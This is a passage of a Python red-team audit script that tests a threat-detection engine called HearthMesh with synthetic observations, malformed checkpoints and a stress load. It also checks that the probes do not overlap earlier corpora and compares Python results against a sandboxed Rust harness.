        "empty_key_rejected": verify_and_decode_checkpoint(blob, b"") is None,
        "oversized_rejected": verify_and_decode_checkpoint(oversized, key) is None,
        "short_1byte_key_rejected": short_rejected,
        "nan_rejected": verify_and_decode_checkpoint(nan_blob, key) is None,
        "bad_plane_rejected": verify_and_decode_checkpoint(bad_plane_blob, key) is None,
        "neg_inode_e_accepted": verify_and_decode_checkpoint(neg_inode_blob, key) is not None,
        "bool_age_accepted": verify_and_decode_checkpoint(bool_age_blob, key) is not None,
        "symlink_rejected": sym_rejected,
        "hardlink_rejected": hard_rejected,
        "hot_cluster_count_after_import": hot_overflow_count,
        "canary_absent": CANARY.encode("ascii") not in blob,
        "esys_lost_after_import": v_esys_post.response_level >= 3,
        "esys_post_level": v_esys_post.response_level,
        "esys_post_rule": v_esys_post.rule_id,
    }

    # RT2_42 extra: Off mode cluster clear check
    eng_o = HearthMeshEngine(mode="adaptive", power="battery")
    eng_o.ingest(MeshObservation(
        ts_ns=BASE_TS, plane="kernel", tactic="credential", e_value=4.5,
        pid=9421, start_ns=9421, lineage_id=9421, session_key=0x4242, cause_key=4201,
    ))
    eng_o.set_mode("off")
    eng_o.set_mode("adaptive")
    v_o = eng_o.ingest(MeshObservation(
        ts_ns=BASE_TS + SECOND, plane="network", tactic="exfil_c2", e_value=4.5,
        pid=9422, start_ns=9422, lineage_id=9422, session_key=0x4242, cause_key=4202,
    ))
    out["RT2_42_CLUSTER_CLEAR_ON_OFF"] = {
        "level_after_off_cycle": v_o.response_level,
        "rule_after_off_cycle": v_o.rule_id,
        "cluster_cleared": v_o.response_level < 3,
    }

    # RT2_44: 5,000-event mixed storm stress latency (Battery)
    eng_s = HearthMeshEngine(mode="adaptive", power="battery")
    durs: list[int] = []
    cues_total = 0
    planes_cycle = ("static", "kernel", "network", "memory", "deception")
    tacs_cycle = ("execution", "credential", "exfil_c2", "persistence")
    for i in range(5000):
        obs = MeshObservation(
            ts_ns=BASE_TS + i * 2_000_000,
            plane=planes_cycle[i % 5],
            tactic=tacs_cycle[i % 4],
            e_value=1.5 + (i % 7) * 0.6,
            pid=10000 + (i % 64),
            start_ns=10000 + (i % 64),
            lineage_id=20000 + (i % 32),
            cause_key=500_000 + i,
            session_key=0x5000 + (i % 8),
            epistemic_u=0.4,
            delta_u_exp=0.4,
        )
        t0 = time.perf_counter_ns()
        v = eng_s.ingest(obs)
        durs.append(time.perf_counter_ns() - t0)
        cues_total += len(v.cues)
    durs.sort()
    out["RT2_44_STRESS_5000_LATENCY_AND_DOS"] = {
        "p50_ns": durs[2500],
        "p99_ns": durs[4950],
        "p99_us": round(durs[4950] / 1000.0, 2),
        "cues_emitted": cues_total,
    }
    return out


def compute_disjointness(probes: list[dict[str, Any]]) -> dict[str, Any]:
    prior_digests: set[str] = set()
    hm2_path = REPO_ROOT / "research" / "hearthmesh_v2" / "corpus" / "hm2_corpus.json"
    hm2 = json.loads(hm2_path.read_text(encoding="utf-8"))
    for k in ("threats", "benign_twins"):
        for item in hm2.get(k, []):
            if "digest_sha256" in item:
                prior_digests.add(item["digest_sha256"])
    for d in hm2.get("manifest", {}).get("digests", {}).values():
        prior_digests.add(d)

    # v1 corpus digests
    v1_corpus_py = REPO_ROOT / "research" / "hearthmesh_v1" / "corpus"
    sys.path.insert(0, str(v1_corpus_py))
    v1_count = 0
    try:
        import mesh_corpus  # type: ignore
        if hasattr(mesh_corpus, "corpus_manifest"):
            m1 = mesh_corpus.corpus_manifest()
            for d in m1.get("digests", {}).values():
                prior_digests.add(d)
                v1_count += 1
        elif hasattr(mesh_corpus, "build_corpus"):
            for s in mesh_corpus.build_corpus():
                canon = json.dumps(s, sort_keys=True, separators=(",", ":"), default=str)
                prior_digests.add(hashlib.sha256(canon.encode("utf-8")).hexdigest())
                v1_count += 1
    except Exception:
        pass

    # v1 redteam digests (if present in JSONs)
    v1_rt_digests = 0
    rt_v1_dir = REPO_ROOT / "research" / "hearthmesh_v1" / "redteam"
    for p in sorted(rt_v1_dir.glob("*.json")):
        try:
            doc = json.loads(p.read_text(encoding="utf-8"))
        except Exception:
            continue
        def _walk(obj: Any) -> None:
            nonlocal v1_rt_digests
            if isinstance(obj, dict):
                for key, val in obj.items():
                    if key in ("digest_sha256", "sha256") and isinstance(val, str) and len(val) == 64:
                        prior_digests.add(val)
                        v1_rt_digests += 1
                    else:
                        _walk(val)
            elif isinstance(obj, list):
                for item in obj:
                    _walk(item)
        _walk(doc)

    probe_digests = [p["digest_sha256"] for p in probes]
    unique_probe_digests = set(probe_digests)
    overlap = unique_probe_digests & prior_digests
    return {
        "hm2_dev_count": len(hm2.get("threats", [])) + len(hm2.get("benign_twins", [])),
        "v1_corpus_digests_scanned": v1_count,
        "v1_redteam_digests_scanned": v1_rt_digests,
        "prior_digest_union_size": len(prior_digests),
        "probe_count": len(probes),
        "unique_probe_digests": len(unique_probe_digests),
        "overlap_count": len(overlap),
        "overlap_digests": sorted(overlap),
    }


def run_rust_harness(probes: list[dict[str, Any]]) -> dict[str, Any]:
    core_dir = (REPO_ROOT / "HearthAV" / "core").resolve()
    cargo_home = (Path.home() / ".cargo").resolve()
    with tempfile.TemporaryDirectory(prefix="hm2-rt-rs-") as td:
        work = Path(td)
        (work / "src").mkdir(parents=True, exist_ok=True)
        (work / "probes.json").write_text(json.dumps(probes, allow_nan=False), encoding="utf-8")
        (work / "Cargo.toml").write_text(
            '[package]\nname = "hm2_rt"\nversion = "0.1.0"\nedition = "2021"\n\n'
            '[dependencies]\n'
            'hearth-abi = { path = "/work/core/crates/hearth-abi" }\n'
            'hearth-fusion = { path = "/work/core/crates/hearth-fusion" }\n'
            'serde_json = "1"\n',
            encoding="utf-8",
        )
        (work / "src" / "main.rs").write_text(RUST_MAIN, encoding="utf-8")
        bash_cmd = (
            "set -euo pipefail; "
            "export CARGO_HOME=/opt/cargo_cache CARGO_TARGET_DIR=/tmp/hm2_rt_target; "
            "cp /work/core/Cargo.lock /work/rt/Cargo.lock; "
            "cd /work/rt; "
            "cargo build --release --offline >&2; "
            "/tmp/hm2_rt_target/release/hm2_rt"
        )
        proc = subprocess.run(
            [
                "docker", "run", "--rm", "--network", "none",
                "-v", f"{core_dir}:/work/core:ro",
                "-v", f"{cargo_home}:/opt/cargo_cache:ro",
                "-v", f"{work}:/work/rt",
                RUST_IMAGE, "bash", "-c", bash_cmd,
            ],
            capture_output=True,
            text=True,
            check=False,
        )
        if proc.returncode != 0:
            raise RuntimeError(f"Rust harness failed (rc={proc.returncode}):\n{proc.stderr}")
        return json.loads(proc.stdout.strip().splitlines()[-1])


def main() -> int:
    probes = build_replay_probes()
    disjoint = compute_disjointness(probes)
    py_replays = {p["id"]: run_python_replay(p) for p in probes}
    py_specials = run_python_specials()
    rs_out = run_rust_harness(probes)
    rs_replays = rs_out["replays"]
    rs_specials = rs_out["specials"]

    # Evaluate parity across all replay probes
    parity_rows = []
    parity_ok = 0
    parity_fail = 0
    for p in probes:
        pid = p["id"]
        pv = py_replays[pid]
        rv = rs_replays[pid]
        eq = (
            pv["last_level"] == rv["last_level"]
            and pv["max_level"] == rv["max_level"]
            and pv["last_rule"] == rv["last_rule"]
            and pv["last_cues"] == rv["last_cues"]
        )
        log_e_diff = round(abs(pv["last_log_e"] - rv["last_log_e"]), 4)
        if eq:
            parity_ok += 1
        else:
            parity_fail += 1
        parity_rows.append({
            "id": pid,
            "kind": p["kind"],
            "surface": p["surface"],
            "digest_sha256": p["digest_sha256"],
            "python": pv,
            "rust": rv,
            "eq_parity": eq,
            "log_e_abs_diff": log_e_diff,
        })

    # Add special probe digest records for total count
    special_ids = sorted(set(py_specials.keys()) | set(rs_specials.keys()))
    total_probes = len(probes) + len(special_ids)

    # Check git status --short HearthAV/
    git_st = subprocess.run(
        ["git", "status", "--short", "HearthAV/"],
        cwd=str(REPO_ROOT),
        capture_output=True,
        text=True,
        check=False,
    )

    report = {
        "audit": "HearthMesh v2 Round 1 Law 4 Independent Red-Team Audit",
        "sha256_disjointness": disjoint,
        "rust_fixed_memory_bytes": rs_out["fixed_memory_bytes"],
        "replay_probe_count": len(probes),
        "special_probe_count": len(special_ids),
        "total_probes": total_probes,
        "replay_parity_matched": parity_ok,
        "replay_parity_mismatched": parity_fail,
        "replay_results": parity_rows,
        "python_specials": py_specials,
        "rust_specials": rs_specials,
        "hearthav_git_status_empty": (git_st.stdout.strip() == ""),
    }
    out_path = REDTEAM_DIR / "round1_results.json"
    out_path.write_text(json.dumps(report, indent=2) + "\n", encoding="utf-8")

    print(f"Disjointness: overlap={disjoint['overlap_count']} / {disjoint['unique_probe_digests']} vs {disjoint['prior_digest_union_size']} prior")
    print(f"Total probes: {total_probes} ({len(probes)} replay + {len(special_ids)} special)")
    print(f"Replay EQ parity: {parity_ok}/{len(probes)} matched, {parity_fail} mismatched")
    print(f"Rust fixed RAM: {rs_out['fixed_memory_bytes']} B")
    for row in parity_rows:
        if not row["eq_parity"]:
            print(f"  [PARITY MISMATCH] {row['id']}: Py=({row['python']['last_level']},{row['python']['last_rule']},{row['python']['last_log_e']},{row['python']['last_cues']}) vs Rs=({row['rust']['last_level']},{row['rust']['last_rule']},{row['rust']['last_log_e']},{row['rust']['last_cues']})")
    print("SPECIALS SUMMARY:")
    for k in special_ids:
        print(f"  {k}:")
        if k in py_specials:
            print(f"    Py: {py_specials[k]}")
        if k in rs_specials:
            print(f"    Rs: {rs_specials[k]}")
    print(f"HearthAV/ clean: {report['hearthav_git_status_empty']}")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
